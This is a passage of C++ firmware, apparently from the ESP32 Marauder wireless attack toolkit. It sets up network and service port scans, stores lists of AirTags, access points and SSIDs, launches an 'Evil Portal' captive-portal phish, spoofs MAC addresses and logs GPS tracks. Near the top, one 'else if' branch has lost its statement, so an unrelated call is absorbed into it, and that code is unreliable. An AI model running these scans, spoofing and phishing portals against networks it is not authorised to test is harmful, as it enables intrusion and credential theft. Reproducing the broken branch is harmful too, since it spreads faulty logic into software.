  else if (scan_mode == WIFI_ARP_SCAN)
    Serial.println(F("Starting ARP Scan with..."));
  // GCOVR_EXCL_START -- scanner presentation requires the hardware TFT renderer.
  this->showNetworkInfo(false);
  this->resetNetworkScanDisplay(
    String("Local ") + this->ip_addr.toString(),
    scan_mode == WIFI_PING_SCAN ? "Scanning live hosts..." : "Scanning ARP neighbors..."
  );
  // GCOVR_EXCL_STOP

  if (scan_mode == WIFI_PING_SCAN)
    buffer_obj.append(F("Starting Ping Scan with..."));
  else if (scan_mode == WIFI_ARP_SCAN)
  this->writeNetworkInfo();

  this->scan_complete = false;
  
  initTime = millis();
}

void WiFiScan::RunPortScanAll(uint8_t scan_mode, uint16_t color) {
  if (scan_mode == WIFI_SCAN_SSH)
    startLog("sshscan");
  else if (scan_mode == WIFI_SCAN_TELNET)
    startLog("telnetscan");
  else if (scan_mode == WIFI_SCAN_SMTP)
    startLog("smtp");
  else if (scan_mode == WIFI_SCAN_DNS)
    startLog("dns");
  else if (scan_mode == WIFI_SCAN_HTTP)
    startLog("http");
  else if (scan_mode == WIFI_SCAN_HTTPS)
    startLog("https");
  else if (scan_mode == WIFI_SCAN_RDP)
    startLog("rdp");
  else
    startLog("portscan");

  this->setLEDMode(MODE_SNIFF);
  /*#ifdef HAS_FLIPPER_LED
    flipper_led.sniffLED();
  #elif defined(XIAO_ESP32_S3)
    xiao_led.sniffLED();
  #elif defined(MARAUDER_M5STICKC)
    stickc_led.sniffLED();
  #else
    led_obj.setMode(MODE_SNIFF);
  #endif*/
  
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_BLACK, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      if (scan_mode == WIFI_PORT_SCAN_ALL)
        display_obj.tft.drawCentreString("Port Scan All",SCREEN_WIDTH / 2,16,2);
      else if (scan_mode == WIFI_SCAN_SSH)
        display_obj.tft.drawCentreString("SSH Scan",SCREEN_WIDTH / 2,16,2);
      else if (scan_mode == WIFI_SCAN_TELNET)
        display_obj.tft.drawCentreString("Telnet Scan",SCREEN_WIDTH / 2,16,2);
      else if (scan_mode == WIFI_SCAN_SMTP)
        display_obj.tft.drawCentreString("SMTP Scan",SCREEN_WIDTH / 2,16,2);
      else if (scan_mode == WIFI_SCAN_DNS)
        display_obj.tft.drawCentreString("DNS Scan",SCREEN_WIDTH / 2,16,2);
      else if (scan_mode == WIFI_SCAN_HTTP)
        display_obj.tft.drawCentreString("HTTP Scan",SCREEN_WIDTH / 2,16,2);
      else if (scan_mode == WIFI_SCAN_HTTPS)
        display_obj.tft.drawCentreString("HTTPS Scan",SCREEN_WIDTH / 2,16,2);
      else if (scan_mode == WIFI_SCAN_RDP)
        display_obj.tft.drawCentreString("RDP Scan",SCREEN_WIDTH / 2,16,2);
    #endif
    this->prepareScanStage(TFT_RED, TFT_BLACK);
  #endif

  this->current_scan_port = 0;
  if ((scan_mode == WIFI_SCAN_SSH) ||
      (scan_mode == WIFI_SCAN_TELNET) ||
      (scan_mode == WIFI_SCAN_SMTP) ||
      (scan_mode == WIFI_SCAN_DNS) ||
      (scan_mode == WIFI_SCAN_HTTP) ||
      (scan_mode == WIFI_SCAN_HTTPS) ||
      (scan_mode == WIFI_SCAN_RDP)) {
    this->current_scan_ip = getNetworkIP(this->ip_addr, this->subnet);
    this->last_scan_ip = IPAddress(0, 0, 0, 0);
  }

  Serial.println(F("Starting Port Scan with..."));
  // GCOVR_EXCL_START -- scanner presentation requires the hardware TFT renderer.
  this->showNetworkInfo(false);

  String scan_target;
  String scan_status;
  if (scan_mode == WIFI_PORT_SCAN_ALL) {
    scan_target = String("Target ") + this->current_scan_ip.toString();
    scan_status = "Scanning ports 1-65535...";
  }
  else {
    const uint16_t service_port =
      scan_mode == WIFI_SCAN_SSH ? 22 :
      scan_mode == WIFI_SCAN_TELNET ? 23 :
      scan_mode == WIFI_SCAN_SMTP ? 25 :
      scan_mode == WIFI_SCAN_DNS ? 53 :
      scan_mode == WIFI_SCAN_HTTP ? 80 :
      scan_mode == WIFI_SCAN_HTTPS ? 443 : 3389;
    scan_target = String("Local ") + this->ip_addr.toString();
    scan_status = String("Scanning service port ") + String(service_port) + "...";
  }
  this->resetNetworkScanDisplay(scan_target, scan_status);
  // GCOVR_EXCL_STOP

  buffer_obj.append(F("Starting Port Scan with..."));
  this->writeNetworkInfo();

  this->scan_complete = false;
  initTime = millis();
}

void WiFiScan::RunLoadATList() {
  #ifdef HAS_SD
    // Prepare to access the file
    File file = sd_obj.getFile(F("/Airtags_0.log"));
    if (!file) {
      Serial.println(F("Could not open /Airtags_0.log"));
      #ifdef HAS_SCREEN
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setCursor(0, 100);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_CYAN);
      
        display_obj.tft.println(F("Could not open /Airtags_0.log"));
      #endif
      return;
    }

    // Prepare JSON
    DynamicJsonDocument doc(10048);
    DeserializationError error = deserializeJson(doc, file);
    if (error) {
      Serial.println(error.c_str());
      file.close();
      #ifdef HAS_SCREEN
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setCursor(0, 100);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_CYAN);
      
        display_obj.tft.println(error.c_str());
      #endif
      return;
    }

    JsonArray array = doc.as<JsonArray>();
    for (JsonObject obj : array) {
      if (!this->checkMem(sizeof(AirTag) + 512)) break;
      AirTag at;
      at.mac = obj["mac"].as<String>();
      at.payloadSize = obj["payload_size"];
      at.payload = hexStringToByteArray(obj["payload"].as<String>());
      at.selected = false;
      marauder::memoryGuardedAdd(airtags, at);
    }

    file.close();

    //doc.clear();

    #ifdef HAS_SCREEN
      display_obj.tft.setTextWrap(false);
      display_obj.tft.setFreeFont(NULL);
      display_obj.tft.setCursor(0, 100);
      display_obj.tft.setTextSize(1);
      display_obj.tft.setTextColor(TFT_CYAN);
    
      display_obj.tft.print(F("Loaded Airtags: "));
      display_obj.tft.println((String)airtags->size());
    #endif
    Serial.print(F("Loaded Airtags:"));
    Serial.println((String)airtags->size());
  #endif
}

void WiFiScan::RunSaveATList(bool save_as) {
  #ifdef HAS_SD
    if (save_as) {
      sd_obj.removeFile(F("/Airtags_0.log"));

      this->startLog("Airtags");

      DynamicJsonDocument jsonDocument(2048);

      JsonArray jsonArray = jsonDocument.to<JsonArray>();
      
      for (int i = 0; i < airtags->size(); i++) {
        const AirTag& at = airtags->get(i);
        JsonObject jsonAt = jsonArray.createNestedObject();
        jsonAt["mac"] = at.mac;
        jsonAt["payload"] = byteArrayToHexString(at.payload);
        jsonAt["payload_size"] = at.payloadSize;
      }

      String jsonString;
      serializeJson(jsonArray, jsonString);

      buffer_obj.append(jsonString);

      #ifdef HAS_SCREEN
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setCursor(0, 100);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_CYAN);
      
        display_obj.tft.print(F("Saved Airtags: "));
        display_obj.tft.println((String)airtags->size());
      #endif
      Serial.print(F("Saved Airtags:"));
      Serial.println((String)airtags->size());
    }
  #endif
}

void WiFiScan::RunLoadAPList() {
  #ifdef HAS_SD
    File file = sd_obj.getFile(F("/APs_0.log"));
    if (!file) {
      Serial.println(F("Could not open /APs_0.log"));
      #ifdef HAS_SCREEN
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setCursor(0, 100);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_CYAN);
        display_obj.tft.println(F("Could not open /APs_0.log"));
      #endif
      return;
    }

    DynamicJsonDocument doc(10048);
    DeserializationError error = deserializeJson(doc, file);
    if (error) {
      Serial.println(error.c_str());
      file.close();
      #ifdef HAS_SCREEN
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setCursor(0, 100);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_CYAN);
        display_obj.tft.println(error.c_str());
      #endif
      return;
    }

    JsonArray array = doc.as<JsonArray>();
    for (JsonObject obj : array) {
      if (!this->checkMem(
              sizeof(AccessPoint) + sizeof(LinkedList<uint16_t>) + 128))
        break;
      AccessPoint ap;

      ap.essid   = obj.containsKey("essid")   ? obj["essid"].as<String>()      : "";
      ap.channel = obj.containsKey("channel") ? obj["channel"].as<uint8_t>()   : 1;
      ap.selected = false;

      if (obj.containsKey("bssid")) {
        //parseBSSID(obj["bssid"], ap.bssid);
        convertMacStringToUint8(obj["bssid"], ap.bssid);
      } else {
        memset(ap.bssid, 0, 6); // Zero BSSID if missing
      }
      Serial.println("Got: " + ap.essid);

      ap.stations = new LinkedList<uint16_t>();

      JsonArray ap_stations = obj["stations"].as<JsonArray>();
      uint16_t staions_index = stations->size();
      uint16_t ap_index = access_points->size() +1;
      for (JsonVariant station_mac : ap_stations) {
        Station sta;
          Serial.printf("  -> %s\n", station_mac.as<const char*>());
          convertMacStringToUint8(station_mac, sta.mac);
          sta.selected = false;
          sta.packets = 0;
          sta.ap = ap_index;
          if (marauder::memoryGuardedAdd(stations, sta)) {
            if (!marauder::memoryGuardedAdd(ap.stations, staions_index)) {
              stations->pop();
              break;
            }
            ++staions_index;
          }
      }

      ap.rssi     = obj.containsKey("rssi")   ? obj["rssi"].as<int>()          : -127;
      ap.packets  = obj.containsKey("packet") ? obj["packet"].as<uint32_t>()   : 0;
      ap.sec      = obj.containsKey("sec")    ? obj["sec"].as<uint8_t>()       : 0;
      ap.wps      = obj.containsKey("wps")    ? obj["wps"].as<bool>()          : false;
      ap.man      = obj.containsKey("man")    ? obj["man"].as<String>()        : "Unknown";
      ap.has_msg_1 = false;
      ap.has_msg_2 = false;
      ap.has_msg_3 = false;
      ap.has_msg_4 = false;

      if (!marauder::memoryGuardedAdd(access_points, ap)) {
        delete ap.stations;
        break;
      }
    }

    file.close();

    #ifdef HAS_SCREEN
      display_obj.tft.setTextWrap(false);
      display_obj.tft.setFreeFont(NULL);
      display_obj.tft.setCursor(0, 100);
      display_obj.tft.setTextSize(1);
      display_obj.tft.setTextColor(TFT_CYAN);
      display_obj.tft.print(F("Loaded APs: "));
      display_obj.tft.println((String)access_points->size());
    #endif
    Serial.print(F("Loaded APs:"));
    Serial.println((String)access_points->size());
  #endif
}

void WiFiScan::RunSaveAPList(bool save_as) {
  #ifdef HAS_SD
    if (save_as) {
      sd_obj.removeFile(F("/APs_0.log"));

      this->startLog("APs");

      DynamicJsonDocument jsonDocument(2048);

      JsonArray jsonArray = jsonDocument.to<JsonArray>();
      
      for (int i = 0; i < access_points->size(); i++) {
        const AccessPoint& ap = access_points->get(i);
        JsonObject jsonAp = jsonArray.createNestedObject();
        jsonAp["essid"] = ap.essid;
        jsonAp["channel"] = ap.channel;

        jsonAp["bssid"] = macToString(ap.bssid);
        jsonAp["rssi"] = ap.rssi;
        jsonAp["packets"] = ap.packets;
        jsonAp["sec"] = ap.sec;
        jsonAp["wps"] = ap.wps;
        jsonAp["man"] = ap.man;
        JsonArray sta_array = jsonAp["stations"].to<JsonArray>();

        uint16_t sta_inx;
        for (int j = 0; j < ap.stations->size(); j++) {
          uint8_t *sta_mac = stations->get(ap.stations->get(j)).mac;
          sta_array.add(macToString(sta_mac));

        }
      }

      String jsonString;
      serializeJson(jsonArray, jsonString);

      buffer_obj.append(jsonString);

      #ifdef HAS_SCREEN
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setCursor(0, 100);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_CYAN);
      
        display_obj.tft.print(F("Saved APs: "));
        display_obj.tft.println((String)access_points->size());
      #endif
      Serial.print(F("Saved APs:"));
      Serial.println((String)access_points->size());
    }
  #endif
}

void WiFiScan::RunLoadSSIDList() {
  #ifdef HAS_SD
    File log_file = sd_obj.getFile(F("/SSIDs_0.log"));
    if (!log_file) {
      Serial.println(F("Could not open /SSIDs_0.log"));
      #ifdef HAS_SCREEN
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setCursor(0, 100);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_CYAN);
      
        display_obj.tft.println(F("Could not open /SSIDs_0.log"));
      #endif
      return;
    }
    while (log_file.available()) {
      String line = log_file.readStringUntil('\n'); // Read until newline character
      this->addSSID(line);
    }

    #ifdef HAS_SCREEN
      display_obj.tft.setTextWrap(false);
      display_obj.tft.setFreeFont(NULL);
      display_obj.tft.setCursor(0, 100);
      display_obj.tft.setTextSize(1);
      display_obj.tft.setTextColor(TFT_CYAN);
    
      display_obj.tft.print(F("Loaded SSIDs: "));
      display_obj.tft.println((String)ssids->size());
    #endif

    log_file.close();

    Serial.print(F("Loaded SSIDs: "));
    Serial.println((String)ssids->size());
  #endif
}

void WiFiScan::RunSaveSSIDList(bool save_as) {
  #ifdef HAS_SD
    if (save_as) {
      sd_obj.removeFile(F("/SSIDs_0.log"));

      this->startLog("SSIDs");

      for (int i = 0; i < ssids->size(); i++) {
        String targ_essid = ssids->get(i).essid;

        if (i < ssids->size() - 1)
          buffer_obj.append(targ_essid + "\n");
        else
          buffer_obj.append(targ_essid);
      }

      #ifdef HAS_SCREEN
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setCursor(0, 100);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_CYAN);
      
        display_obj.tft.print(F("Saved SSIDs: "));
        display_obj.tft.println((String)ssids->size());
      #endif
      Serial.print(F("Saved SSIDs: "));
      Serial.println((String)ssids->size());
    }
  #endif
}

void WiFiScan::RunEvilPortal(uint8_t scan_mode, uint16_t color) {
  startLog("evil_portal");

  this->setLEDMode(MODE_SNIFF);

  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_WHITE, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      display_obj.tft.drawCentreString(" Evil Portal ",SCREEN_WIDTH / 2,16,2);
    #endif
    this->prepareScanStage(TFT_MAGENTA, TFT_BLACK);
  #endif

  #ifdef HAS_IDF_3
    esp_wifi_init(&cfg);
  #endif

  evil_portal_obj.begin(ssids, access_points);
  this->wifi_initialized = true;
  initTime = millis();
}

// Function to start running a beacon scan
void WiFiScan::RunAPScan(uint8_t scan_mode, uint16_t color) {
  if (scan_mode != WIFI_SCAN_AP_STA)
    startPcap("ap");
  else
    startPcap("ap_sta");

  this->setLEDMode(MODE_SNIFF);
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_BLACK, color);
    if (scan_mode != WIFI_SCAN_AP_STA)
      display_obj.tft.setTextColor(TFT_WHITE, color);
    else
      display_obj.tft.setTextColor(TFT_BLACK, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      if (scan_mode != WIFI_SCAN_AP_STA)
        display_obj.tft.drawCentreString(text_table4[44],SCREEN_WIDTH / 2,16,2);
      else
        display_obj.tft.drawCentreString("Scan AP/STA",SCREEN_WIDTH / 2,16,2);
    #endif
    this->prepareScanStage(TFT_GREEN, TFT_BLACK);
  #endif

  delete access_points;
  access_points = new LinkedList<AccessPoint>();

  esp_netif_init();
  esp_event_loop_create_default();

  esp_wifi_init(&cfg2);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  this->setWiFiMode(WIFI_MODE_NULL, apSnifferCallbackFull);
  this->changeChannel(this->set_channel);
  this->wifi_initialized = true;
  initTime = millis();
}

void WiFiScan::RunClearStations() {
  #ifdef HAS_SCREEN
    display_obj.tft.setTextWrap(false);
    display_obj.tft.setFreeFont(NULL);
    display_obj.tft.setCursor(0, 100);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_CYAN);
  
    display_obj.tft.println(F(text_table4[45]));
    display_obj.tft.println(text_table4[46] + (String)this->clearList(CLEAR_STA));
  #else
    this->clearList(CLEAR_STA);
  #endif
}

void WiFiScan::RunClearAPs() {
  #ifdef HAS_SCREEN
    display_obj.tft.setTextWrap(false);
    display_obj.tft.setFreeFont(NULL);
    display_obj.tft.setCursor(0, 100);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_CYAN);
  
    display_obj.tft.println(F(text_table4[9]));
    display_obj.tft.println(text_table4[10] + (String)this->clearList(CLEAR_APS));
    display_obj.tft.println(F(text_table4[45]));
    display_obj.tft.println(text_table4[46] + (String)this->clearList(CLEAR_STA));
  #else
    this->clearList(CLEAR_APS);
    this->clearList(CLEAR_STA);
  #endif
}

void WiFiScan::RunClearSSIDs() {
  #ifdef HAS_SCREEN
    display_obj.tft.setTextWrap(false);
    display_obj.tft.setFreeFont(NULL);
    display_obj.tft.setCursor(0, 100);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_CYAN);
  
    display_obj.tft.println(F(text_table4[11]));
    display_obj.tft.println(text_table4[12] + (String)this->clearList(CLEAR_SSID));
  #else
    this->clearList(CLEAR_SSID);
  #endif
}

void WiFiScan::setMac() {
  wifi_mode_t currentWiFiMode;
  esp_wifi_get_mode(&currentWiFiMode);
  esp_wifi_set_mac(WIFI_IF_AP, this->ap_mac);
  esp_wifi_set_mac(WIFI_IF_STA, this->sta_mac);
}

void WiFiScan::RunSetMac(uint8_t * mac, bool ap) {
  if (ap) {
    for (int i = 0; i < 6; i++) {
      this->ap_mac[i] = mac[i];
    }
  }
  else {
    for (int i = 0; i < 6; i++) {
      this->sta_mac[i] = mac[i];
    }
  }

  if (ap) Serial.println("Setting AP MAC: " + macToString(this->ap_mac));
  else Serial.println("Setting STA MAC: " + macToString(this->sta_mac));

  #ifdef HAS_SCREEN
    display_obj.tft.setTextWrap(false);
    display_obj.tft.setFreeFont(NULL);
    display_obj.tft.setCursor(0, 100);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
    if (ap) display_obj.tft.println("Setting AP MAC: " + screenMac(macToString(this->ap_mac)));
    else display_obj.tft.println("Setting STA MAC: " + screenMac(macToString(this->sta_mac)));
  #endif
}

void WiFiScan::RunGenerateRandomMac(bool ap) {
  if (ap) generateRandomMac(this->ap_mac);
  else generateRandomMac(this->sta_mac);

  if (ap) Serial.println("Setting AP MAC: " + macToString(this->ap_mac));
  else Serial.println("Setting STA MAC: " + macToString(this->sta_mac));

  #ifdef HAS_SCREEN
    display_obj.tft.setTextWrap(false);
    display_obj.tft.setFreeFont(NULL);
    display_obj.tft.setCursor(0, 100);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
    if (ap) display_obj.tft.println("Setting AP MAC: " + screenMac(macToString(this->ap_mac)));
    else display_obj.tft.println("Setting STA MAC: " + screenMac(macToString(this->sta_mac)));
  #endif
}

void WiFiScan::RunGenerateSSIDs(int count) {
  #ifdef HAS_SCREEN
    display_obj.tft.setTextWrap(false);
    display_obj.tft.setFreeFont(NULL);
    display_obj.tft.setCursor(0, 100);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_CYAN);
  
    display_obj.tft.println(F(text_table4[13]));
  
    display_obj.tft.println(text_table4[14] + (String)this->generateSSIDs());
    display_obj.tft.println(text_table4[15] + (String)ssids->size());
  #else
    this->generateSSIDs(count);
  #endif
}

void WiFiScan::logPoint(String lat, String lon, float alt, String datetime, bool poi) {
  datetime.replace(" ", "T");
  datetime += "Z";

  if (!poi)
    buffer_obj.append("    <trkpt lat=\"" + lat + "\" lon=\"" + lon + "\">\n");
  else
    buffer_obj.append("    <wpt lat=\"" + lat + "\" lon=\"" + lon + "\">\n");
  buffer_obj.append("      <ele>" + String(alt, 2) + "</ele>\n");
  buffer_obj.append("      <time>" + datetime + "</time>\n");
  if (!poi)
    buffer_obj.append("    </trkpt>\n");
  else
    buffer_obj.append("    </wpt>\n");
  //gpxFile.flush();
}

void WiFiScan::writeHeader(bool poi) {
  //Serial.println(F("Writing header to GPX file..."));
  buffer_obj.append(F("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"));
  buffer_obj.append(F("<gpx version=\"1.1\" creator=\"ESP32 GPS Logger\" xmlns=\"http://www.topografix.com/GPX/1/1\">\n"));
  if (!poi)
    buffer_obj.append(F("  <trk>\n"));
  buffer_obj.append(F("    <name>ESP32 Track</name>\n"));
  if (!poi)
    buffer_obj.append(F("    <trkseg>\n"));
}

void WiFiScan::writeFooter(bool poi) {
  //Serial.println(F("Writing footer to GPX file...\n"));
  if (!poi) {
    buffer_obj.append(F("    </trkseg>\n"));
    buffer_obj.append(F("  </trk>\n"));
  }
  buffer_obj.append(F("</gpx>\n"));
}

void WiFiScan::RunSetupGPSTracker(uint8_t scan_mode) {
  if (scan_mode == GPS_TRACKER) {
    this->startGPX("tracker");
    this->gps_tracker_stats.reset(millis());
  }
  else if (scan_mode == GPS_POI)
    this->startGPX("poi");

  this->writeHeader(scan_mode == GPS_POI);
  initTime = millis();
}

bool WiFiScan::RunGPSInfo(bool tracker, bool display, bool poi) {
  bool return_val = true;
  #ifdef HAS_GPS
    String text=gps_obj.getText();
    const uint32_t now_ms = millis();

    if (tracker) {
      if (gps_obj.getFixStatus()) {
        this->logPoint(gps_obj.getLat(), gps_obj.getLon(), gps_obj.getAlt(), gps_obj.getDatetime(), poi);
        if (!poi) {
          this->gps_tracker_stats.update(gps_obj.getLatInt(), gps_obj.getLonInt(),
                                         gps_obj.getAccuracy(), now_ms);
        }
      }
      else
        return_val = false;
    }

    if (display) {
      //Serial.println(F("Refreshing GPS Data on screen..."));
      #ifdef HAS_SCREEN
        const int16_t content_top = (SCREEN_HEIGHT / 3) - 6;
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setTextSize(1);
        display_obj.tft.fillRect(0, content_top, SCREEN_WIDTH,
                                 SCREEN_HEIGHT - content_top, TFT_BLACK);

        if (!gps_obj.getFixStatus()) {
          return_val = false;
        }

        if (tracker && !poi) {
          const bool compact = SCREEN_HEIGHT <= 160 || SCREEN_WIDTH <= 160;
          const bool expanded = SCREEN_HEIGHT >= 240 && SCREEN_WIDTH >= 200;
          const uint32_t elapsed_seconds = this->gps_tracker_stats.elapsedMs(now_ms) / 1000;
          const uint32_t elapsed_hours = elapsed_seconds / 3600;
          const uint8_t elapsed_minutes = (elapsed_seconds / 60) % 60;
          const uint8_t elapsed_secs = elapsed_seconds % 60;
          char elapsed_text[16];
          snprintf(elapsed_text, sizeof(elapsed_text), "%02lu:%02u:%02u",
                   static_cast<unsigned long>(elapsed_hours), elapsed_minutes, elapsed_secs);
          const float distance_m = this->gps_tracker_stats.distanceMeters();
          const String distance_text = distance_m >= 1000.0f
              ? String(distance_m / 1000.0f, 2) + " km"
              : String(distance_m, 1) + " m";

          if (compact) {
            display_obj.tft.setCursor(0, content_top + 6);
            display_obj.tft.setTextColor(gps_obj.getFixStatus() ? TFT_GREEN : TFT_RED);
            display_obj.tft.print(gps_obj.getFixStatus() ? F("FIX") : F("NO FIX"));
            display_obj.tft.setTextColor(TFT_CYAN);
            display_obj.tft.println("  SAT " + gps_obj.getNumSatsString() + "  " + elapsed_text);
            display_obj.tft.println("DIST " + distance_text);
            display_obj.tft.println("LAT  " + gps_obj.getLat());
            display_obj.tft.println("LON  " + gps_obj.getLon());
            display_obj.tft.println("ALT " + String(gps_obj.getAlt(), 1) + "m  ACC " +
                                    String(gps_obj.getAccuracy(), 1) + "m");
            display_obj.tft.println("SPD " + String(this->gps_tracker_stats.speedMetersPerSecond() * 3.6f, 1) +
                                    "km/h  PTS " + String(this->gps_tracker_stats.loggedPoints()));
            display_obj.tft.println("UTC " + gps_obj.getDatetime());
          }
          else {
            int16_t y = content_top + 10;
            display_obj.tft.setCursor(8, y);
            display_obj.tft.setTextColor(gps_obj.getFixStatus() ? TFT_GREEN : TFT_RED);
            display_obj.tft.setTextSize(expanded ? 2 : 1);
            display_obj.tft.print(gps_obj.getFixStatus() ? F("GPS FIX") : F("NO GPS FIX"));
            display_obj.tft.setTextColor(TFT_CYAN);
            display_obj.tft.setTextSize(1);
            display_obj.tft.setCursor(SCREEN_WIDTH - 72, y + 3);
            display_obj.tft.print("SATS " + gps_obj.getNumSatsString());

            y += expanded ? 30 : 18;
            display_obj.tft.setCursor(8, y);
            display_obj.tft.setTextSize(expanded ? 2 : 1);
            display_obj.tft.println(distance_text);
            display_obj.tft.setTextSize(1);
            display_obj.tft.setCursor(SCREEN_WIDTH / 2, y + (expanded ? 4 : 0));
            display_obj.tft.println(elapsed_text);

            y += expanded ? 28 : 16;
            display_obj.tft.setCursor(8, y);
            display_obj.tft.println("LAT  " + gps_obj.getLat());
            display_obj.tft.setCursor(8, y + 16);
            display_obj.tft.println("LON  " + gps_obj.getLon());
            display_obj.tft.setCursor(8, y + 36);
            display_obj.tft.println("ALT " + String(gps_obj.getAlt(), 1) + " m");
            display_obj.tft.setCursor(SCREEN_WIDTH / 2, y + 36);
            display_obj.tft.println("ACC " + String(gps_obj.getAccuracy(), 1) + " m");
            display_obj.tft.setCursor(8, y + 52);
            display_obj.tft.println("SPEED " + String(this->gps_tracker_stats.speedMetersPerSecond() * 3.6f, 1) + " km/h");
            display_obj.tft.setCursor(SCREEN_WIDTH / 2, y + 52);
            display_obj.tft.println("POINTS " + String(this->gps_tracker_stats.loggedPoints()));
            if (expanded) {
              display_obj.tft.setCursor(8, y + 72);
              display_obj.tft.println("UTC " + gps_obj.getDatetime());
              display_obj.tft.setCursor(8, y + 88);
              display_obj.tft.setTextColor(TFT_GREEN);
              display_obj.tft.println(F("GPX LOGGING ACTIVE"));
            }
          }
        }
        else {
          display_obj.tft.setCursor(0, SCREEN_HEIGHT / 3);
          display_obj.tft.setTextColor(TFT_CYAN);
          display_obj.tft.println(gps_obj.getFixStatus() ? F("  Good Fix: Yes") : F("  Good Fix: No"));
          if (text != "") display_obj.tft.println("      Text: " + text);
          display_obj.tft.println(" Sats: " + gps_obj.getNumSatsString());
          display_obj.tft.println("  Acc: " + String(gps_obj.getAccuracy()));
          display_obj.tft.println("  Lat: " + gps_obj.getLat());
          display_obj.tft.println("  Lon: " + gps_obj.getLon());
          display_obj.tft.println("  Alt: " + String(gps_obj.getAlt()));
          display_obj.tft.println("  D/T: " + gps_obj.getDatetime());
        }
      #endif

      // Display to serial
      Serial.println(F("==== GPS Data ===="));
      if (gps_obj.getFixStatus())
        Serial.println(F("  Fix: Yes"));
      else
        Serial.println(F("  Fix: No"));
        
      if(text != "") Serial.println("      Text: " + text);

      Serial.println(" Sats: " + gps_obj.getNumSatsString());
      Serial.println("  Acc: " + (String)gps_obj.getAccuracy());
      Serial.println("  Lat: " + gps_obj.getLat());
      Serial.println("  Lon: " + gps_obj.getLon());
      Serial.println("  Alt: " + (String)gps_obj.getAlt());
      Serial.println("  D/T: " + gps_obj.getDatetime());
      if (tracker && !poi) {
        Serial.println(" Dist: " + String(this->gps_tracker_stats.distanceMeters(), 1) + " m");
        Serial.println(" Speed: " + String(this->gps_tracker_stats.speedMetersPerSecond() * 3.6f, 1) + " km/h");
        Serial.println(" Elapsed: " + String(this->gps_tracker_stats.elapsedMs(now_ms) / 1000) + " s");
        Serial.println(" Points: " + String(this->gps_tracker_stats.loggedPoints()));
      }
    }
  #endif

  return return_val;
}

void WiFiScan::RunGPSNmea() {
  #ifdef HAS_GPS
    LinkedList<nmea_sentence_t> *buffer=gps_obj.get_queue();
    bool queue_enabled=gps_obj.queue_enabled();

    String gxgga = gps_obj.generateGXgga();
    String gxrmc = gps_obj.generateGXrmc();

    if(!buffer||!queue_enabled)
      gps_obj.flush_queue();
    #ifndef HAS_SCREEN
      else
        gps_obj.flush_text();
    #else
      // Get screen position ready
      int offset=100;
      if((SCREEN_HEIGHT / 3)<offset)
        offset=SCREEN_HEIGHT/3; //for smaller screens
      if(offset<(TOP_FIXED_AREA+6))
        offset=TOP_FIXED_AREA+6; //absolute minimium
      display_obj.tft.setTextWrap(false);
      display_obj.tft.setFreeFont(NULL);
      display_obj.tft.setCursor(0, offset);
      display_obj.tft.setTextSize(1);
      display_obj.tft.setTextColor(TFT_GREEN);

      // Clean up screen first
      display_obj.tft.fillRect(0, offset-6, SCREEN_WIDTH, SCREEN_HEIGHT - (offset-6), TFT_BLACK);

      #ifdef GPS_NMEA_SCRNLINES
        int lines=GPS_NMEA_SCRNLINES;
      #else
        int lines=TEXT_HEIGHT;
        if(lines>((TFT_HEIGHT-offset-BOT_FIXED_AREA)/10))
          lines=(TFT_HEIGHT-offset-BOT_FIXED_AREA)/10;
      #endif

      String text=gps_obj.getText();
      if(queue_enabled){
        int queue=gps_obj.getTextQueueSize();
        if(queue>0){
          display_obj.tft.println(gps_obj.getTextQueue());
          lines-=queue; //used lines for text display
        }
        else
          if(text != ""){
            display_obj.tft.println(text);
            lines--;
          }
      }
      else
        if(text != ""){
          display_obj.tft.println(text);
          lines--;
        }

      #if GPS_NMEA_SCRNWRAP
        lines-=((gxgga.length()-1)/STANDARD_FONT_CHAR_LIMIT) + 1;
        lines-=((gxrmc.length()-1)/STANDARD_FONT_CHAR_LIMIT) + 1;
        display_obj.tft.setTextWrap(GPS_NMEA_SCRNWRAP);
      #else
        lines-=2; //two self-genned messages
      #endif
    #endif

    if(buffer && queue_enabled){
      int size=buffer->size();
      if(size){
        gps_obj.new_queue();
        for(int i=0;i<size;i++){
